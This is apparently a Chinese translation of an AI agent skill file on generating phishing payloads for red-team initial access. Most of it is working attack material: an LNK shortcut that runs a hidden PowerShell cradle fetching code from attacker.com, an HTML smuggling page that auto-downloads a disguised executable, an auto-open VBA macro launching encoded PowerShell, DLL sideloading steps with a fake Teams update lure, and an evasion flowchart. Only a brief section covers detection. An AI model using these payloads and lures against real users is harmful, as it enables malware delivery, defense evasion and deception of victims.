---
name: phishing-payload-generation
title: 钓鱼 Payload 生成
description: 生成复杂的初始访问 Payload，旨在绕过邮件网关与端点杀毒系统，同时执行命令与控制（C2）代理。使用本技能为红队行动制作恶意 LNK、ISO、武器化 Office 文档与 HTML 走私技术。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [phishing, initial-access, payload-generation, html-smuggling, lnk, macro, red-teaming]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/initial-access/phishing-payload-generation/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# 钓鱼 Payload 生成

## 使用场景
- 在启动红队行动、需要通过鱼叉式钓鱼在企业网络内获得立足点时。
- 在评估客户邮件安全网关（Proofpoint、Mimecast）或端点检测的有效性时。
- 为理解现代威胁行为者如何绕过传统的 `.exe` 与 `.doc` 宏限制。


## 前置条件
- 目标环境的授权范围与交战规则
- 攻击/分析平台上已安装适当的工具
- 理解目标技术栈与架构
- 准备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：ISO 容器内的 LNK（快捷方式）文件（规避 Mark-of-the-Web）

```text
# 概念：Windows 会给从互联网下载的文件添加“Mark of the Web”（MotW）隐藏属性，
# 从而封锁宏并警告用户。
# 历史上，ISO（磁盘映像）文件不会为其内部包含的文件继承 MotW，
# 这使其成为 Payload 投递的黄金标准。

# 1. Payload 构造：
# 创建一个恶意快捷方式文件（`Invoice.lnk`）。
# 目标路径：`C:\Windows\System32\cmd.exe /c "start /B powershell.exe -w hidden -c IEX(New-Object Net.WebClient).DownloadString('http://attacker.com/payload.ps1')"`
# 图标：将图标改为 Microsoft Word 或 PDF 以欺骗用户。

# 2. 打包：
# 生成一个干净的 HTML 文件或诱饵 PDF，与 LNK 放在一起。
# 使用 `mkisofs` 或 Impacket 将 `.lnk` 与 decoy.pdf 编译进 `Financial_Report_Q3.iso`。

# 3. 执行：
# 受害者双击该 ISO（Windows 会将其原生挂载为 DVD 驱动器）。
# 受害者双击 `Invoice.lnk`。
# 该快捷方式执行不可见的 PowerShell 下载 cradle，完全绕过 MotW 警告。
```

### 阶段 2：HTML 走私（绕过网络网关）

```html
<!-- 概念：邮件网关（防火墙、代理）会扫描附件中的恶意软件特征。 -->
<!-- HTML 走私利用在受害者本地浏览器内执行的 JavaScript，以数学方式
     组装恶意 Payload，从而绕过网络级入侵检测系统（IDS）。 -->

<!-- 1. 走私 Payload（Invoice.html）： -->
<html>
    <body>
        <h2>Loading secure document... Please wait.</h2>
        <script>
            // 恶意 EXE 被转换为 base64 字符串或加密的字节数组。
            // 防火墙只能看到无害的 HTML 文本经过网络。
            var base64Payload = "TVqQAAMAAAAEAAAA//8AALgAAAAAAAAAQA..."; 
            
            // 在浏览器内存中重建字节
            var byteString = atob(base64Payload);
            var buffer = new ArrayBuffer(byteString.length);
            var intArray = new Uint8Array(buffer);
            for (var i = 0; i < byteString.length; i++) {
                intArray[i] = byteString.charCodeAt(i);
            }
            
            // 创建 Blob 并触发自动本地下载
            var blob = new Blob([buffer], { type: 'application/octet-stream' });
            var url = window.URL.createObjectURL(blob);
            var a = document.createElement("a");
            a.href = url;
            a.download = "Secure_Company_Invoice_Update.exe";
            document.body.appendChild(a);
            a.click(); // 无需服务器交互即可自动下载！
        </script>
    </body>
</html>
```

### 阶段 3：武器化 Office 文档（VBA 宏）

```vb
' 概念：绝对经典。如今受到高度监控，但经过大量定制后仍然有效。
' 使用 Microsoft 的 Visual Basic for Applications（VBA）在文档打开时执行代码。

' 1. 创建一个 Word 文档。确保它要求用户点击"Enable Content"
' （例如，使用一张图片写着"This document is protected. Click Enable Content to view"）。

' 2. 嵌入宏（在文档打开时持续运行）：
Sub AutoOpen()
    ExecutePayload
End Sub

Sub Document_Open()
    ExecutePayload
End Sub

Sub ExecutePayload()
    ' 规避：不要直接调用 Shell()。使用 WMI 进行断连执行。
    Dim objWMIService As Object
    Dim objStartup As Object
    Dim objConfig As Object
    Dim objProcess As Object
    
    Set objWMIService = GetObject("winmgmts:\\.\root\cimv2")
    Set objStartup = objWMIService.Get("Win32_ProcessStartup")
    Set objConfig = objStartup.SpawnInstance_
    
    ' 隐藏窗口
    objConfig.ShowWindow = 0 
    
    Set objProcess = GetObject("winmgmts:\\.\root\cimv2:Win32_Process")
    
    ' 调用位于隐藏文档属性或远程 URL 中的混淆 Payload
    objProcess.Create "powershell.exe -w hidden -enc JABz...";, Null, objConfig, intProcessID
End Sub
```

### 阶段 4：通过 ZIP/RAR 进行 DLL 侧加载

```text
# 概念：如果你投放一个恶意 Payload（例如 `payload.exe`），AV 会立即标记它。
# 相反，取一个高度可信、经过数字签名的应用（例如 Microsoft Teams Updater，`teams.exe`）。
# 该应用易受 DLL 劫持。当它运行时，会自动从其当前目录加载 `version.dll`。

# 1. 将你的恶意 C2 代码编译为 `version.dll`。
# 2. 将合法的、Microsoft 签名的 `teams.exe` 与你的恶意 `version.dll` 一起打包进 ZIP 文件。
# 3. 对用户进行钓鱼："请运行附件 ZIP 中紧急的 Teams 更新补丁"。
# 4. 用户点击 `teams.exe`。Windows Defender 分析它，看到有效的 Microsoft 签名，并允许执行。
# 5. `teams.exe` 盲目地将相邻的 `version.dll`（你的 Payload）加载进其受信任的内存空间。
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[分析目标防御] --> B{网关是否剥离显式 EXE/DLL/Msi 附件？}
    B -->|是| C{Microsoft Office 是否默认封锁来自互联网的宏？}
    B -->|否| D[部署 DLL 侧加载 ZIP]
    C -->|是| E[宏失败风险高。使用 ISO/LNK 或 HTML 走私]
    E --> F[HTML 走私通过浏览器生成来投递 Payload]
    E --> G[ISO/VHD 包装为内部 LNK 绕过 Mark-of-the-Web]
    C -->|否/未知| H[部署高度混淆、受密码保护的 VBA 宏]
```

## 🔵 蓝队检测与防御
- **封锁 ISO/VHD 附件**：恶意行为者激进地使用 ISO、VHD 与 IMG 文件，正是因为遗留安全控制无法扫描磁盘容器内部，因此在安全邮件网关（SEG）封锁这些扩展名。
- **宏加固（GPO）**：Microsoft 推出了一项更新，原生阻止从互联网下载的文档执行 VBA 宏。确保组策略对象（GPO）_"Block macros from running in Office files from the Internet"_ 在全组织范围内被严格执行。
- **Mark of the Web（MotW）审计**：训练端点检测与响应（EDR）解决方案密切监控进程树。如果某个具有 MotW 属性的进程（例如下载的 ISO）启动 `cmd.exe`、`powershell.exe` 或 `cscript.exe` 作为子进程，则将此高度可疑的启发式活动动态终止执行。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| 初始访问（Initial Access） | 网络攻击的第一阶段；在边界网络内获得立足点 |
| Mark of the Web（MotW） | Windows 为从互联网下载的文件添加的隐藏 NTFS 备用数据流（ADS）。它会触发 Office 中受保护视图等安全检查 |
| HTML 走私（HTML Smuggling） | 一种规避技术，利用 HTML5/JavaScript 在浏览器内原生生成文件（Blob），以绕过边界深度包检测 |
| DLL 侧加载（DLL Sideloading） | 将恶意动态链接库放置在完全合法、受信任的可执行文件旁边，通过原生加载优先级劫持执行流 |

## 输出格式
```
红队行动简报：初始访问 Payload 生成
=============================================================
目标：绕过企业隔离邮件网关（SEG）并部署 Cobalt Strike。
技术：HTML 走私（T1204.002）

描述：
为绕过被重度过滤的边界，经典的 `.exe` 投递范式被放弃。红队利用 HTML 走私来构造规避型 Payload。

开发了一个伪装成紧急"Microsoft 365 Password Expiration Notification"的 HTML 文档。在 `<script>` 标签内嵌入了一个 base64 编码、AES-256 加密的字节数组，代表一个 DLL 侧加载 ZIP 归档，其中包含一个合法的、已签名的 Microsoft 实用程序以及恶意 C2 加载器。

执行流程：
1. 目标点击钓鱼邮件中的链接。
2. 浏览器导航到攻击者托管的 HTML 页面。
3. 企业防火墙深度包检测扫描传入的 HTML，观察到有效的 DOM 结构与 JavaScript，未发现二进制特征。
4. HTML 在受害者 Chrome 浏览器的内存中本地渲染。JavaScript 自动解密 AES payload，在内存中生成 ZIP blob，并触发自动化的 `window.href` 下载脚本。
5. ZIP 文件直接落到受害者的硬盘上，绕过网络过滤。

影响：
C2 植入物成功越过价值数百万美元的边界安全基础设施完成投递。
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Outflank：[HTML Smuggling Explained](https://outflank.nl/blog/2018/08/14/html-smuggling-explained/)
- Microsoft Security：[Macros from the internet are blocked by default in Office](https://learn.microsoft.com/en-us/deployoffice/security/internet-macros-blocked)
- MITRE ATT&CK：[Spearphishing Attachment (T1566.001)](https://attack.mitre.org/techniques/T1566/001/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/initial-access/phishing-payload-generation/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
